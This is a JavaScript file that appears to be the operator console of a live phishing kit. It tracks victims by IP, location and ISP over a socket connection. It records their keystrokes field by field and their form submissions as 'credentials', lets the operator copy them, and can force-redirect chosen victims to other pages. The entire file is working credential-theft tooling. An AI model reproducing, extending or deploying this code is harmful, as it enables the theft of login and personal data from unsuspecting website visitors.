document.addEventListener('DOMContentLoaded', () => {
    const socket = io();
    const tableBody = document.getElementById('visitors-body');
    const searchInput = document.getElementById('target-search');
    const redirectModal = document.getElementById('redirect-modal');
    const redirectSelect = document.getElementById('redirect-select');
    const redirectCustom = document.getElementById('redirect-custom-input');
    const toast = document.getElementById('toast');
    const storageKey = 'operations-credentials-v1';
    let currentTargetIp = null;
    let toastTimer;

    let credentialStore;
    try {
        credentialStore = JSON.parse(sessionStorage.getItem(storageKey) || '{}');
    } catch (_) {
        credentialStore = {};
    }

    const copyIcon = '<svg fill="none" stroke="currentColor" viewBox="0 0 24 24" stroke-width="1.8"><rect width="13" height="13" x="9" y="9" rx="2"/><path d="M5 15H4a2 2 0 01-2-2V4a2 2 0 012-2h9a2 2 0 012 2v1"/></svg>';
    const openIcon = '<svg fill="none" stroke="currentColor" viewBox="0 0 24 24" stroke-width="2"><path stroke-linecap="round" stroke-linejoin="round" d="M9 18l6-6-6-6"/></svg>';

    function saveCredentials() {
        try { sessionStorage.setItem(storageKey, JSON.stringify(credentialStore)); } catch (_) {}
    }

    function getCredentialState(ip) {
        if (!credentialStore[ip]) credentialStore[ip] = { fields: {}, submissions: [] };
        if (!credentialStore[ip].fields) credentialStore[ip].fields = {};
        if (!Array.isArray(credentialStore[ip].submissions)) credentialStore[ip].submissions = [];
        return credentialStore[ip];
    }

    function cleanObject(value) {
        if (!value || typeof value !== 'object' || Array.isArray(value)) return {};
        const result = {};
        Object.entries(value).forEach(([key, item]) => {
            if (item === null || item === undefined) result[key] = '';
            else if (typeof item !== 'object') result[key] = String(item);
        });
        return result;
    }

    function fieldsToText(fields) {
        return Object.entries(fields || {}).map(([key, value]) => `${key}: ${value}`).join('\n');
    }

    function showToast(message) {
        toast.textContent = message;
        toast.hidden = false;
        clearTimeout(toastTimer);
        toastTimer = setTimeout(() => { toast.hidden = true; }, 2200);
    }

    async function copyText(text, button) {
        if (!text) return showToast('No captured data to copy yet.');
        try {
            await navigator.clipboard.writeText(text);
        } catch (_) {
            const helper = document.createElement('textarea');
            helper.value = text;
            helper.style.position = 'fixed';
            helper.style.opacity = '0';
            document.body.appendChild(helper);
            helper.select();
            document.execCommand('copy');
            helper.remove();
        }
        if (button) {
            button.classList.add('copied');
            setTimeout(() => button.classList.remove('copied'), 1200);
        }
        showToast('Copied to clipboard.');
    }

    function updateStats() {
        document.getElementById('stat-active-count').textContent = document.querySelectorAll('.visitor-row').length;
    }

    function showEmptyState() {
        if (document.querySelector('.visitor-row')) return;
        tableBody.innerHTML = '<div class="empty-state" id="empty-placeholder"><svg fill="none" stroke="currentColor" viewBox="0 0 24 24" stroke-width="1.5"><path stroke-linecap="round" stroke-linejoin="round" d="M17 21v-2a4 4 0 00-4-4H5a4 4 0 00-4 4v2m22 0v-2a4 4 0 00-3-3.87M16 3.13a4 4 0 010 7.75M13 7a4 4 0 11-8 0 4 4 0 018 0z"/></svg><strong>No active visitors</strong><span>New sessions will appear here in real time.</span></div>';
        updateStats();
    }

    function applySearch() {
        const term = searchInput.value.trim().toLowerCase();
        document.querySelectorAll('.visitor-row').forEach((row) => {
            const state = getCredentialState(row.dataset.ip);
            const haystack = `${row.textContent} ${JSON.stringify(state.fields)}`.toLowerCase();
            row.style.display = !term || haystack.includes(term) ? '' : 'none';
        });
    }

    function refreshRowActivity(ip) {
        const state = getCredentialState(ip);
        const fieldCount = Object.keys(state.fields).length;
        document.querySelectorAll('.visitor-row').forEach((row) => {
            if (row.dataset.ip !== ip) return;
            const activity = row.querySelector('.activity-text');
            const copyButton = row.querySelector('[data-copy-ip]');
            copyButton.hidden = fieldCount === 0;
            row.classList.toggle('has-activity', fieldCount > 0);
            if (state.lastAction) {
                activity.textContent = state.lastAction;
                activity.classList.add('live');
            } else if (fieldCount) {
                activity.textContent = `${fieldCount} live field${fieldCount === 1 ? '' : 's'}`;
                activity.classList.add('live');
            }
        });
    }

    function addVisitorRow(data) {
        if (!data || !data.socketId || !data.ip) return;
        const existing = document.getElementById(`visitor-${data.socketId}`);
        if (existing) {
            if (data.url) existing.querySelector('.visitor-url').textContent = data.url;
            return;
        }

        const placeholder = document.getElementById('empty-placeholder');
        if (placeholder) placeholder.remove();

        const row = document.createElement('article');
        row.className = 'visitor-row';
        row.id = `visitor-${data.socketId}`;
        row.dataset.ip = data.ip;

        const identity = document.createElement('div');
        identity.className = 'visitor-identity';
        const ipLine = document.createElement('div');
        ipLine.className = 'visitor-ip-line';
        const dot = document.createElement('span');
        dot.className = 'status-dot';
        const ip = document.createElement('span');
        ip.className = 'visitor-ip';
        ip.textContent = data.ip;
        ipLine.append(dot, ip);
        const open = document.createElement('a');
        open.className = 'visitor-open';
        open.href = `/dash?ip=${encodeURIComponent(data.ip)}`;
        open.innerHTML = `Open console ${openIcon}`;
        identity.append(ipLine, open);

        const location = document.createElement('div');
        location.className = 'visitor-location visitor-location-col';
        location.textContent = data.location || 'Unknown location';
        if (data.isp) location.title = `ISP: ${data.isp}`;

        const url = document.createElement('div');
        url.className = 'visitor-url visitor-url-col';
        url.textContent = data.url || 'Unknown page';
        url.title = data.url || '';

        const activity = document.createElement('div');
        activity.className = 'visitor-activity';
        const activityText = document.createElement('span');
        activityText.className = 'activity-text';
        activityText.textContent = 'Waiting for input';
        const copyButton = document.createElement('button');
        copyButton.type = 'button';
        copyButton.className = 'icon-btn copy-field-btn';
        copyButton.dataset.copyIp = data.ip;
        copyButton.title = 'Copy all live credentials';
        copyButton.setAttribute('aria-label', 'Copy all live credentials');
        copyButton.innerHTML = copyIcon;
        copyButton.hidden = true;
        activity.append(activityText, copyButton);

        const actions = document.getElementById('visitor-actions-template').content.cloneNode(true);
        row.append(identity, location, url, activity, actions);
        tableBody.prepend(row);
        refreshRowActivity(data.ip);
        updateStats();
        applySearch();
    }

    function closeRedirectModal() {
        redirectModal.hidden = true;
        currentTargetIp = null;
        redirectCustom.value = '';
    }

    function redirectVisitor(ip, url) {
        if (!ip || !url) return;
        socket.emit('force_redirect', { targetIp: ip, url });
        showToast(`Redirect sent to ${ip}.`);
    }

    tableBody.addEventListener('click', (event) => {
        const row = event.target.closest('.visitor-row');
        if (!row) return;
        const ip = row.dataset.ip;
        const redirectButton = event.target.closest('[data-redirect]');
        if (redirectButton) return redirectVisitor(ip, redirectButton.dataset.redirect);
        if (event.target.closest('[data-more-redirects]')) {
            currentTargetIp = ip;
            document.getElementById('redirect-target-ip').textContent = ip;
            redirectModal.hidden = false;
            redirectSelect.focus();
            return;
        }
        const copyButton = event.target.closest('[data-copy-ip]');
        if (copyButton) copyText(fieldsToText(getCredentialState(ip).fields), copyButton);
    });

    document.getElementById('close-redirect').addEventListener('click', closeRedirectModal);
    redirectModal.addEventListener('click', (event) => {
        if (event.target === redirectModal) closeRedirectModal();
    });
    document.addEventListener('keydown', (event) => {
        if (event.key === 'Escape' && !redirectModal.hidden) closeRedirectModal();
    });
    document.getElementById('send-redirect-btn').addEventListener('click', () => {
        const url = redirectCustom.value.trim() || redirectSelect.value;
        if (!url || !currentTargetIp) return;
        redirectVisitor(currentTargetIp, url);
        closeRedirectModal();
    });
    searchInput.addEventListener('input', applySearch);

    socket.on('connect', () => socket.emit('admin_join'));
    socket.on('initial_visitors', (visitors) => visitors.forEach(addVisitorRow));
    socket.on('new_visitor', addVisitorRow);

    socket.on('visitor_disconnected', (data) => {
        const socketId = typeof data === 'string' ? data : data.socketId;
        const row = document.getElementById(`visitor-${socketId}`);
        if (row) row.remove();
        showEmptyState();
        updateStats();
    });

    socket.on('visitor_activity', (data) => {
        if (!data || !data.ip || data.ip === 'Unknown') return;
        const state = getCredentialState(data.ip);

        if (data.type === 'input_change' && (data.field || data.target) && data.value !== undefined) {
            const field = String(data.field || data.target);
            const value = data.value === null ? '' : String(data.value);
            state.fields[field] = value;
            state.lastAction = `${field}: ${value || '(empty)'}`;
        } else if (data.type === 'form_submit') {
            const fields = cleanObject(data.details);
            Object.assign(state.fields, fields);
            state.submissions.unshift({ timestamp: data.timestamp || Date.now(), fields });
            state.submissions = state.submissions.slice(0, 20);
            state.lastAction = `Submitted ${Object.keys(fields).length} field${Object.keys(fields).length === 1 ? '' : 's'}`;
        } else {
            return;
        }

        saveCredentials();
        refreshRowActivity(data.ip);
        applySearch();
    });
});
